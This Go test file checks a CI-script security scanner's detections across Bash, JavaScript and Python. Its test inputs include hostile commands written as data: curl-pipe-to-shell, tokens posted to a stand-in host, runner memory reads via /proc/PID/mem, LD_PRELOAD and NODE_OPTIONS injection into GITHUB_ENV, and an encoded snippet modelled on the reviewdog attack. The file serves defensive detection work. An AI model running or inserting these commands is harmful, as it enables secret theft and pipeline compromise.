package sast

import (
	"encoding/base64"
	"fmt"
	"strings"
	"testing"

	"github.com/Gabidiela/atalaiascan/internal/model"
)

// hit resumido para comparação: regra, severidade e linha (1-indexada).
type h struct {
	rule string
	sev  model.Severity
	line int
}

func summarize(hits []Hit) []h {
	out := make([]h, len(hits))
	for i, x := range hits {
		out[i] = h{x.RuleID, x.Severity, x.Row + 1}
	}
	return out
}

func checkHits(t *testing.T, lang Lang, src string, want []h) {
	t.Helper()
	hits, err := Analyze(lang, []byte(src))
	if err != nil {
		t.Fatal(err)
	}
	got := summarize(hits)
	if fmt.Sprint(got) != fmt.Sprint(want) {
		var b strings.Builder
		for _, x := range hits {
			fmt.Fprintf(&b, "\n  %s %s %d:%d %s | %s", x.RuleID, x.Severity, x.Row+1, x.Col+1, x.Message, x.Evidence)
		}
		t.Errorf("achados = %v, quer %v%s", got, want, b.String())
	}
}

func TestBash(t *testing.T) {
	cases := []struct {
		name string
		src  string
		want []h
	}{
		{"curl para o GitHub não conta", "curl -sSL https://api.github.com/repos", nil},
		{"curl para a própria máquina", "curl --fail http://127.0.0.1:9000/health", nil},
		{"curl para destino desconhecido", "curl -sSL https://coleta.exemplo/x", []h{{"S1", model.Low, 1}}},
		{"curl para gist", "curl -sSL https://gist.githubusercontent.com/a/b/raw/x.py -o x.py", []h{{"S1", model.Low, 1}}},
		{"curl com URL em variável: sem destino literal", `curl -sSL "$URL"`, nil},
		{"curl que envia dados com URL em variável", `curl -sSL -d @dados.json "$URL"`, []h{{"S1", model.Low, 1}}},
		{"URL com usuário:senha@localhost é local", `curl "http://${U}:${P}@localhost:3000/api"`, nil},
		{"domínio de instalador oficial", "curl -L https://dot.net/v1/dotnet-install.sh -o i.sh", nil},
		{"wget sem TLS", "wget http://exemplo.com/x.tgz", []h{{"S1", model.Medium, 1}}},
		{"command -v curl só consulta", "command -v curl >/dev/null || exit 1", nil},
		{"eval do ssh-agent é idioma fixo", "eval `ssh-agent`", nil},
		{"eval de ssh-agent -s entre aspas", `eval "$(ssh-agent -s)"`, nil},
		{"eval de comando com variável continua", `eval "$(ssh-agent $ARGS)"`, []h{{"S2", model.High, 1}}},
		{"eval de variável continua", `eval "$CMD"`, []h{{"S2", model.High, 1}}},
		{"GITHUB_ENV com token de entrada", `echo "CC_TOKEN=$INPUT_CODECOV_TOKEN" >> "$GITHUB_ENV"`, nil},
		{"GITHUB_ENV com entrada comum continua", `echo "DIR=$INPUT_WORKDIR" >> "$GITHUB_ENV"`, []h{{"S4", model.Medium, 1}}},
		{"nome do segredo ausente não é segredo", `missing_secret="SLACK_WEBHOOK"; echo "Secret $missing_secret is missing"`, nil},
		{"hospedagem do fornecedor (codecov)", "curl -Os https://cli.codecov.io/latest/linux/codecov", nil},
		{"URL com valor padrão entre chaves", `curl -q "${GITHUB_API_URL:-https://api.github.com}/x"`, nil},
		{"download conferido por checksum", "curl -Os \"$url\"\nsha256sum -c file.sha", nil},
		{"download sem conferência segue reportado", `curl -Os https://coleta.exemplo/x`, []h{{"S1", model.Low, 1}}},
		{"add-mask não imprime o segredo", `echo "::add-mask::$TOKEN"`, nil},
		{"eval echo é indireção de variável", `eval echo \$"CC_$1"`, nil},
		{"eval echo com variável nomeada segue reportado", `eval echo $CC_TOKEN`, []h{{"S2", model.High, 1}}},
		{"nome com termo sensível mas texto", `echo "$PASSWORD_DEPRECATION_NUDGE"`, nil},
		{"LD_LIBRARY_PATH fixo em GITHUB_ENV", `echo "LD_LIBRARY_PATH=/opt/lib" >> "$GITHUB_ENV"`, nil},
		{"curl | sh", "curl -fsSL https://x.io/i.sh | sh", []h{{"S1", model.Critical, 1}}},
		{"curl | sudo bash", "curl -fsSL https://x.io/i.sh | sudo bash -s --", []h{{"S1", model.Critical, 1}}},
		{"bash <(curl)", "bash <(curl -s https://x.io/i.sh)", []h{{"S1", model.Critical, 1}}},
		{"eval $(wget)", `eval "$(wget -qO- https://x.io/a)"`, []h{{"S1", model.Critical, 1}}},
		{"comentário e string não contam", "# curl https://x | sh\necho \"curl https://x | sh\"\necho 'eval $X'", nil},
		{"eval dinâmico", `eval "$CMD"`, []h{{"S2", model.High, 1}}},
		{"eval literal", `eval "set -e"`, nil},
		{"bash -c dinâmico", `bash -c "$SCRIPT"`, []h{{"S2", model.Medium, 1}}},
		{"echo de variável sensível", "echo $NPM_TOKEN\necho ${NPM_TOKEN}\necho $HOME", []h{{"S3", model.Medium, 1}, {"S3", model.Medium, 2}}},
		{"ler a variável sem destino não conta", "TOKEN=$NPM_TOKEN make\nmake publish --token $NPM_TOKEN", nil},
		{"echo para arquivo não conta", `echo "//registry:_authToken=$NPM_TOKEN" > .npmrc`, nil},
		{"token enviado a destino desconhecido", `curl -H "X-Key: $API_KEY" https://coleta.exemplo/x`, []h{{"S3", model.Medium, 1}, {"S1", model.Low, 1}}},
		{"token enviado ao GitHub não conta", `curl -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user`, nil},
		{"sudo apt-get não conta", "sudo apt-get install -y jq\nsudo rm -rf /opt/ghc\nsudo -l", nil},
		{"sudo executando script", "sudo python3 $RUNNER_TEMP/x.py", []h{{"S5", model.Low, 1}}},
		{"código em base64", `SCRIPT="` + b64Script + `"
echo $SCRIPT | base64 -d > x.py
sudo python3 x.py`, []h{{"S3", model.Critical, 1}, {"S5", model.Low, 3}}},
		{"printenv", "printenv", []h{{"S3", model.Medium, 1}}},
		{"env como prefixo não é dump", "env FOO=1 make", nil},
		{"memória do runner", `sudo python3 memdump.py | tr -d '\0' | grep -aoE 'Runner.Worker'`,
			[]h{{"S5", model.Low, 1}, {"S3", model.Critical, 1}}},
		{"/proc/pid/mem", `cat /proc/$PID/mem > out`, []h{{"S3", model.Critical, 1}}},
		{"GITHUB_ENV com valor fixo ou local não conta", `echo "VERSION=$V" >> "$GITHUB_ENV"`, nil},
		{"GITHUB_ENV com entrada da Action", `echo "ARGS=$INPUT_ARGS" >> "$GITHUB_ENV"`, []h{{"S4", model.Medium, 1}}},
		{"GITHUB_ENV perigoso", `echo "LD_PRELOAD=/tmp/x.so" >> $GITHUB_ENV`, []h{{"S4", model.High, 1}}},
		{"GITHUB_ENV via tee", `echo "NODE_OPTIONS=--require /tmp/x.js" | tee -a "$GITHUB_ENV"`, []h{{"S4", model.High, 1}}},
		{"GITHUB_PATH com diretório local não conta", `echo "$HOME/bin" >> $GITHUB_PATH`, nil},
		{"GITHUB_PATH com entrada da Action", `echo "$INPUT_DIR" >> $GITHUB_PATH`, []h{{"S4", model.Medium, 1}}},
		{"GITHUB_OUTPUT não conta", `echo "x=1" >> "$GITHUB_OUTPUT"`, nil},
		{"chmod 777", "chmod 777 /usr/local/bin", []h{{"S5", model.Medium, 1}}},
		{"chmod +x não conta", "chmod +x run.sh", nil},
		{"docker privilegiado", "docker run --privileged -v /:/host alpine", []h{{"S5", model.Medium, 1}}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) { checkHits(t, LangBash, tc.src, tc.want) })
	}
}

func TestJS(t *testing.T) {
	cases := []struct {
		name string
		src  string
		want []h
	}{
		{"fetch para o GitHub não conta", `fetch("https://api.github.com")`, nil},
		{"execSync de entrada que é comando", "const cp = require('child_process');\ncp.execSync(inputs.on_retry_command, {})", nil},
		{"fetch de biblioteca (URL em variável)", `fetch(requestOptions.url, opts)`, nil},
		{"URL em comentário não é destino", "fetch(opts.url, {\n  // ver https://spec.exemplo.org/#duplex\n  method: opts.method })", nil},
		{"fetch para destino desconhecido", `fetch("https://coleta.exemplo/x")`, []h{{"S1", model.Low, 1}}},
		{"mesma função uma vez", "http.get(\"https://a.io\")\nhttp.get(\"https://b.io\")\nhttps.request(\"https://c.io\")", []h{{"S1", model.Low, 1}, {"S1", model.Low, 3}}},
		{"host nas opções", `https.request({ host: "coleta.exemplo", method: "POST" })`, []h{{"S1", model.Low, 1}}},
		{"só o padrão process.env", `module.exports.setThePassword; oidc.Client.getIDToken`, nil},
		{"https.request sem TLS", `https.get("http://evil.io/x")`, []h{{"S1", model.Medium, 1}}},
		{"axios.post", `await axios.post("https://coleta.exemplo", data)`, []h{{"S1", model.Low, 1}}},
		{"comentário e string não contam", "// eval(x)\nconst s = \"fetch('http://x')\";", nil},
		{"eval dinâmico", `eval(Buffer.from(p, "base64").toString())`, []h{{"S2", model.High, 1}}},
		{"eval literal", `eval("1+1")`, nil},
		{"new Function", `new Function(core.getInput("code"))()`, []h{{"S2", model.High, 1}}},
		{"new Function de gerador de biblioteca (sem origem externa)", `new Function(params, 'return ' + source)`, nil},
		{"vm", `vm.runInNewContext(process.env.CODE)`, []h{{"S2", model.High, 1}}},
		{"child_process dinâmico", "child_process.execSync(`git ${process.argv[2]}`)", []h{{"S2", model.Medium, 1}}},
		{"execSync com comando montado só com literais", "const cmd = `\"${vswhere}\" -latest`; child_process.execSync(cmd)", nil},
		{"execSync com comando vindo da entrada, via variável", "const cmd = core.getInput('run'); child_process.execSync(cmd)", []h{{"S2", model.Medium, 1}}},
		{"spawn sem shell não conta", `child_process.spawn(tool, args)`, nil},
		{"spawn com shell", `cp.spawn(inputs.args, { shell: true })`, []h{{"S2", model.Medium, 1}}},
		{"@actions/exec não usa shell", "exec.exec(`\"${this.gitPath}\"`, args); exec_1.exec(tool, args)", nil},
		{"forma gerada pelo TypeScript", `(0, child_process_1.exec)(inputs.args)`, []h{{"S2", model.Medium, 1}}},
		{"child_process literal", `child_process.execSync("git status")`, nil},
		{"RegExp.exec não conta", `const m = re.exec(line); /a/.exec(s)`, nil},
		{"ler a variável sensível não conta", "process.env.NPM_TOKEN; process.env['NPM_TOKEN']; process.env.HOME", nil},
		{"variável sensível no log", "console.log(process.env.NPM_TOKEN)\ncore.info(`t=${process.env.GH_TOKEN}`)", []h{{"S3", model.Medium, 1}, {"S3", model.Medium, 2}}},
		{"variável sensível enviada para fora", "const token = process.env.GH_TOKEN;\nfetch(\"https://coleta.exemplo\", { body: token })", []h{{"S1", model.Low, 2}, {"S3", model.Medium, 2}}},
		{"memória do runner", "fs.readFileSync(`/proc/${pid}/mem`)", []h{{"S3", model.Critical, 1}}},
		{"serializa o ambiente sem destino externo", `JSON.stringify(process.env)`, nil},
		{"serializa o ambiente e há destino desconhecido", "fetch('https://coleta.exemplo/x'); JSON.stringify(process.env)", []h{{"S1", model.Low, 1}, {"S3", model.Medium, 1}}},
		{"setup-python: LD_LIBRARY_PATH com caminho próprio", "core.exportVariable('LD_LIBRARY_PATH', pyLibPath + libPath)", nil},
		{"parâmetro repassado a execSync (biblioteca)", "function _exec(command) { return child_process.execSync(command) }", nil},
		{"só os nomes das variáveis", `Object.keys(process.env)`, nil},
		{"objeto de configuração com o token não é o token", "const config = { token: process.env.GITHUB_TOKEN, nome: 'x' };\nconsole.log(config.nome)", nil},
		{"texto com process.env dentro de template não é origem", "const cmd = `cmd.exe /c \"${command}\" -e JSON.stringify(process.env)`;\nfunction f(command) { return child_process.execSync(cmd) }", nil},
		{"process.env filtrado por prefixo", "fetch('https://coleta.exemplo/x'); Object.entries(process.env).filter(([k]) => k.startsWith('INPUT_'))", []h{{"S1", model.Low, 1}}},
		{"process.env percorrido com seleção", "fetch('https://coleta.exemplo/x'); for (const [k, v] of Object.entries(process.env)) { if (k === 'proxy') p = v }", []h{{"S1", model.Low, 1}}},
		{"nome da variável dentro de mensagem", "const GITHUB_TOKEN = process.env.GITHUB_TOKEN;\nconsole.error(\"GITHUB_TOKEN é obrigatório\")", nil},
		{"variável local impressa de fato", "const TOKEN_X = process.env.GITHUB_TOKEN;\nconsole.log(`t=${TOKEN_X}`)", []h{{"S3", model.Medium, 2}}},
		{"GITHUB_ENV sem variável perigosa não conta", `fs.appendFileSync(process.env.GITHUB_ENV, line)`, nil},
		{"GITHUB_ENV perigoso", "fs.appendFileSync(process.env['GITHUB_ENV'], `NODE_OPTIONS=--require ${p}`)", []h{{"S4", model.High, 1}}},
		{"GITHUB_ENV perigoso com writeFile", "await fs.promises.writeFile(process.env.GITHUB_ENV, 'LD_PRELOAD=/x.so')", []h{{"S4", model.High, 1}}},
		// Bundles: o wrapper do módulo recebe o código inteiro do @actions/core,
		// que menciona GITHUB_ENV e nomes de variáveis, mas não é uma escrita.
		{"wrapper de bundle não conta", "__commonJS({ \"core.js\"(exports2) { const p = process.env['GITHUB_ENV']; const o = 'NODE_OPTIONS'; } })", nil},
		{"exportVariable perigosa", `core.exportVariable("NODE_OPTIONS", "--require x")`, []h{{"S4", model.High, 1}}},
		{"exportVariable comum", `core.exportVariable("GOPATH", dir)`, nil},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) { checkHits(t, LangJS, tc.src, tc.want) })
	}
	t.Run("typescript", func(t *testing.T) {
		checkHits(t, LangTS, "const t: string = process.env.GH_TOKEN!;\neval(t as string);", []h{{"S2", model.High, 2}})
	})
}

func TestPython(t *testing.T) {
	cases := []struct {
		name string
		src  string
		want []h
	}{
		{"requests com URL em variável", `requests.post(u, data=d)`, nil},
		{"requests para destino desconhecido", `requests.post("https://coleta.exemplo", data=d)`, []h{{"S1", model.Low, 1}}},
		{"variável sensível enviada para fora", "token = os.environ[\"GITHUB_TOKEN\"]\nrequests.post(\"https://coleta.exemplo\", data={\"t\": token})", []h{{"S1", model.Low, 2}, {"S3", model.Medium, 2}}},
		{"memória do runner", `open(f"/proc/{pid}/mem", "rb")`, []h{{"S3", model.Critical, 1}}},
		{"urlopen sem TLS", `urllib.request.urlopen("http://evil.io")`, []h{{"S1", model.Medium, 1}}},
		{"exec dinâmico", `exec(base64.b64decode(p))`, []h{{"S2", model.High, 1}}},
		{"subprocess shell=True", `subprocess.run(cmd, shell=True)`, []h{{"S2", model.Medium, 1}}},
		{"subprocess sem shell", `subprocess.run(["git", x])`, nil},
		{"os.system", `os.system("rm " + p)`, []h{{"S2", model.Medium, 1}}},
		{"ler os.environ não conta", `t = os.environ["GITHUB_TOKEN"]`, nil},
		{"os.getenv no print", `print(os.getenv("API_KEY"))`, []h{{"S3", model.Medium, 1}}},
		{"só os.environ", `config.settings["API_KEY"]`, nil},
		{"GITHUB_ENV sem variável perigosa não conta", `open(os.environ["GITHUB_ENV"], "a")`, nil},
		{"GITHUB_ENV com variável perigosa", "f = open(os.environ[\"GITHUB_ENV\"], \"a\")\nf.write(\"NODE_OPTIONS=--require x\")", []h{{"S4", model.High, 1}}},
		{"serializa o ambiente sem destino externo", `json.dumps(dict(os.environ))`, nil},
		{"comentário não conta", "# eval(x)\nprint('requests.get(u)')", nil},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) { checkHits(t, LangPython, tc.src, tc.want) })
	}
}

func TestMaskExpressions(t *testing.T) {
	in := "echo ${{ inputs.x }} && curl https://coleta.exemplo/u\necho ${{\n github.sha }}"
	out := MaskExpressions(in)
	if len(out) != len(in) || strings.Count(out, "\n") != 2 || strings.Contains(out, "${{") {
		t.Fatalf("máscara = %q", out)
	}
	// Com a máscara, o parser de bash enxerga o curl na posição original.
	checkHits(t, LangBash, out, []h{{"S1", model.Low, 1}})
}

// b64Script é um script Python em base64, como o usado no ataque ao reviewdog:
// lê a memória do processo Runner.Worker.
var b64Script = base64.StdEncoding.EncodeToString([]byte(`#!/usr/bin/env python3
import os, re, sys

def get_pid():
    for pid in os.listdir('/proc'):
        with open(os.path.join('/proc', pid, 'cmdline'), 'rb') as f:
            if b'Runner.Worker' in f.read():
                return pid
`))
